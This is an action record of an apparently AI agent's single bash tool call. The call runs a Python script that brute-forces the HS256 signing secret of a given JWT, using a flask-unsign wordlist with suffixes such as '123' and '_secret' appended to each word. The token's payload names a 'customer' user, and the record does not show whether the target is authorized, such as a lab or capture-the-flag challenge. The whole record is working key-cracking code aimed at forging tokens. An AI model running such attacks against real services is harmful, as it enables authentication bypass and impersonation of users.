# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'EOF'\nimport hmac, hashlib, base64\njwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs'\nh,p,s = jwt.split('.')\nmsg = f'{h}.{p}'.encode()\nwant = s.encode()\nwl='/home/djx/.local/lib/python3.10/site-packages/flask_unsign_wordlist/wordlists/all.txt'\n# try with common prefixes/suffixes appended to each word\nmods = ['', '1', '123', '!', '2024', '_jwt', '-jwt', 'jwt', '_key', '_secret', '-secret-key']\nn=0\nfound=None\nfor line in open(wl,'rb'):\n    w=line.rstrip(b'\\n').rstrip(b'\\r')\n    for m in mods:\n        k=w+m.encode()\n        n+=1\n        if base64.urlsafe_b64encode(hmac.new(k,msg,hashlib.sha256).digest()).rstrip(b'=')==want:\n            found=k; break\n    if found: break\nprint('attempts',n,'found',found)\nEOF","timeout":300},"identifier":"jwt_key_variations_brute"}
```

